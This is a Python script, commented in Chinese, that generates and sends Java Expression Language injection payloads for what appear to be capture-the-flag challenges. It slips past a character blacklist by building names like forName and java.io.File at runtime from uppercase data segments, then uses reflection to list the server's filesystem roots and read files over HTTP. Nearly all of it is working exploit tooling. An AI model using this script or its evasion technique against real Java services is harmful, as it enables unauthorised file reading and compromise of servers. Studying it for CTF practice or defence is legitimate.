#!/usr/bin/env python3
"""el_inject_gen —— 受限字符集 EL 注入 payload 生成器骨架。

适用:表达式求值上下文(Bean Validation 消息模板 / 模板引擎 / 规则引擎)
把用户输入拼进表达式,且前面有逐子串黑名单(禁引号/数字/算术/关键字)。

核心思想(详见 playbooks/web.md §2「表达式注入决策树」):
  1) 探针矩阵先行:自指探针(`${var}`)零区分度禁止判死活,必须用
     "结果≠输入"的表达式(`${var.length()}`);字面量回显=求值异常≠EL 关闭。
  2) 黑名单禁的是"拼写"不是"调用":forName/getMethod 的名字参数全部
     运行时构造,禁词只挡打字。
  3) 根对象阶梯:变量 → 字面量([].getClass())→ [].getClass().getClass()
     = java.lang.Class → getMethod(运行时串) 无限反射。
  4) 大小写敏感黑名单 → 数据段全大写(FOR/JAVA/RUNTIME 合法)+ 运行时
     toLowerCase() 还原;混大小写方法名按段拼:lower("GET")+"R"+lower("UNTIME")。
  5) 无数字字面量 → [[],[],...].size()(n 个空列表);无引号 → 数据段
     substring/concat。
  6) 直接 .method() 点调用不经过字符串,禁词管不着;只有做
     invoke/getMethod **参数**时方法名才需要运行时构造。

用法(复制到 ~/ctf-data/<ch>/ 后改「配置区」):
  python3 el_inject_gen.py smoke          # 求值链冒烟:forName(File).toString()
  python3 el_inject_gen.py ls 0 40        # listRoots()[0].listFiles()[k].toString()
  python3 el_inject_gen.py read 21        # Files.readString(path)
  python3 el_inject_gen.py --selftest     # 离线自检(布局/WAF断言/渲染)
"""
import argparse
import http.cookiejar
import json
import sys
import urllib.request

# ======================= 配置区(复制后改这里) =======================
# 1) 目标黑名单(逐子串、大小写敏感;从源码/响应里提取)
BANNED = ['"', "'", '#', '>', '<', 'bash', '&', '|', ';', '`', '~', '*',
          'for', 'while', 'goto', 'if', 'Runtime', 'class', 'java', 'Name',
          'char', 'Process', 'cmd', 'eval', 'Char', 'true', 'false',
          '+', '-', '/', '%'] + [str(d) for d in range(10)]

# 2) 目标 HTTP 面
BASE = 'http://10.0.0.1:1337'                       # ← 改
def make_body(payload):                              # ← 改:请求体构造
    return json.dumps({"firstName": "Abcd", "lastName": "Efgh",
                       "description": "Ijkl", "country": payload}).encode()

def extract_message(resp_text):                      # ← 改:回显字段抽取
    return json.loads(resp_text)["violations"][0]["message"]

# 3) 根变量名(探针矩阵确认过存在且可方法分派的那个)
V = "validatedValue"
# ====================================================================

# 数据段片段表:(键, 输出片段, 数据段原文, 变换 lower/asis)
# 输出片段=运行时拼出的串;原文=写进输入数据段的字(必须过黑名单)。
SEGMENTS = [
    ("for",    "for",            "FOR",              "lower"),
    ("N",      "N",              "N",                "asis"),
    ("ame",    "ame",            "AME",              "lower"),
    ("jio",    "java.io.",       "JAVA.IO.",         "lower"),
    ("File",   "File",           "File",             "asis"),
    ("jnio",   "java.nio.file.", "JAVA.NIO.FILE.",   "lower"),
    ("Files",  "Files",          "Files",            "asis"),
    ("Path",   "Path",           "Path",             "asis"),
    ("list",   "list",           "LIST",             "lower"),
    ("R",      "R",              "R",                "asis"),
    ("oots",   "oots",           "OOTS",             "lower"),
    ("read",   "read",           "READ",             "lower"),
    ("S",      "S",              "S",                "asis"),
    ("tring",  "tring",          "TRING",            "lower"),
]
STRINGS = {                       # 需要运行时构造的完整串 → 片段键序列
    "forName":            ["for", "N", "ame"],
    "java.io.File":       ["jio", "File"],
    "java.nio.file.Files": ["jnio", "Files"],
    "java.nio.file.Path":  ["jnio", "Path"],
    "listRoots":          ["list", "R", "oots"],
    "readString":         ["read", "S", "tring"],
}

# ---------------- 引擎(一般无需改) ----------------
def N(n):
    """整数字面量:n 个空列表的列表取 size。"""
    return "[" + ",".join(["[]"] * n) + "].size()"


def sub(a, b):
    return f"{V}.substring({N(a)},{N(b)})"


def low(e):
    return f"({e}).toLowerCase()"


_OFF, _MODE = {}, {}
DATA = ""
_pos = 0
for _key, _out, _raw, _mode in SEGMENTS:
    _OFF[_key] = (_pos, _pos + len(_raw))
    _MODE[_key] = _mode
    DATA += _raw
    _pos += len(_raw)


def seg_expr(key):
    a, b = _OFF[key]
    e = sub(a, b)
    return low(e) if _MODE[key] == "lower" else e


def S(name):
    """运行时构造字符串的 EL 表达式。"""
    parts = [seg_expr(k) for k in STRINGS[name]]
    e = parts[0]
    for p in parts[1:]:
        e = f"{e}.concat({p})"
    return e


CLASS = "[].getClass().getClass()"          # java.lang.Class


def forName(cls_expr):
    """Class.getMethod(运行时拼的 "forName", String.class).invoke(null, cls)"""
    return f"{CLASS}.getMethod({S('forName')},{V}.getClass()).invoke(null,{cls_expr})"


def payload(el):
    p = DATA + "${" + el + "}"
    bad = [b for b in BANNED if b in p]
    assert not bad, f"WAF would block (substrings {bad}) — fix data/segments"
    return p


# ---------------- HTTP harness ----------------
_cj = http.cookiejar.CookieJar()
_op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(_cj))


def run(el, tag=""):
    p = payload(el)
    req = urllib.request.Request(BASE + '/', data=make_body(p),
                                 headers={'Content-Type': 'application/json'})
    try:
        r = _op.open(req, timeout=20)
        st, out = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        st, out = e.code, e.read().decode()
    try:
        msg = extract_message(out)
    except Exception:
        msg = out[:200]
    ok = "${" not in msg        # 字面量回显=求值异常;WAF 拦一般是 403/另一页面
    print(f"[{tag}] {'EL-OK ' if ok else 'EL-FAIL'} [{st}] {msg[:250]}")
    return ok, msg


def roots():
    """File.listRoots() 的 File[](forName 反射链)。"""
    return f"{forName(S('java.io.File'))}.getMethod({S('listRoots')}).invoke(null)"


def stage_smoke():
    run(f"{forName(S('java.io.File'))}.toString()", "smoke")


def stage_ls(a, b):
    for k in range(a, b):
        ok, msg = run(f"{roots()}[{N(0)}].listFiles()[{N(k)}].toString()", f"ls k={k}")
        if ok and 'flag' in msg.lower():
            print('FLAG FILE:', msg.rsplit(' is not', 1)[0] if ' is not' in msg else msg)
            return


def stage_read(k):
    flagfile = f"{roots()}[{N(0)}].listFiles()[{N(k)}]"
    el = (f"{forName(S('java.nio.file.Files'))}"
          f".getMethod({S('readString')},{forName(S('java.nio.file.Path'))})"
          f".invoke(null,{flagfile}.toPath())")
    run(el, f"read k={k}")


# ---------------- 离线自检 ----------------
def selftest():
    # 1) 布局不变量:数据段切片 == 片段原文
    for key, _out, raw, _mode in SEGMENTS:
        a, b = _OFF[key]
        assert DATA[a:b] == raw, (key, DATA[a:b], raw)
    # 2) 片段原文+样例 payload 全部过黑名单
    p = payload(f"{forName(S('java.io.File'))}.toString()")
    assert p.startswith(DATA) and "${" in p
    for b in BANNED:
        assert b not in p, f"banned {b!r} leaked into payload"
    # 3) 渲染 sanity:N/低化/拼接形状
    assert N(0) == "[].size()" and N(3) == "[[],[],[]].size()"
    jio = _OFF["jio"]
    assert seg_expr("jio").startswith(f"({V}.substring({N(jio[0])},{N(jio[1])})).toLowerCase()")
    assert "concat" in S("forName")
    print(f"[selftest] el_inject_gen PASS (data={len(DATA)}B, sample payload {len(p)}B)")
    print("[sample]", p[:160] + "..." if len(p) > 160 else p)
    return 0


def main():
    ap = argparse.ArgumentParser(description="受限字符集 EL 注入生成器骨架")
    ap.add_argument('cmd', nargs='?', choices=['smoke', 'ls', 'read'])
    ap.add_argument('a', nargs='?', type=int)
    ap.add_argument('b', nargs='?', type=int)
    ap.add_argument('--selftest', action='store_true')
    args = ap.parse_args()
    if args.selftest:
        return selftest()
    if args.cmd == 'smoke':
        stage_smoke()
    elif args.cmd == 'ls':
        stage_ls(args.a or 0, args.b or 40)
    elif args.cmd == 'read':
        stage_read(args.a)
    else:
        ap.print_help()
    return 0


if __name__ == '__main__':
    sys.exit(main())
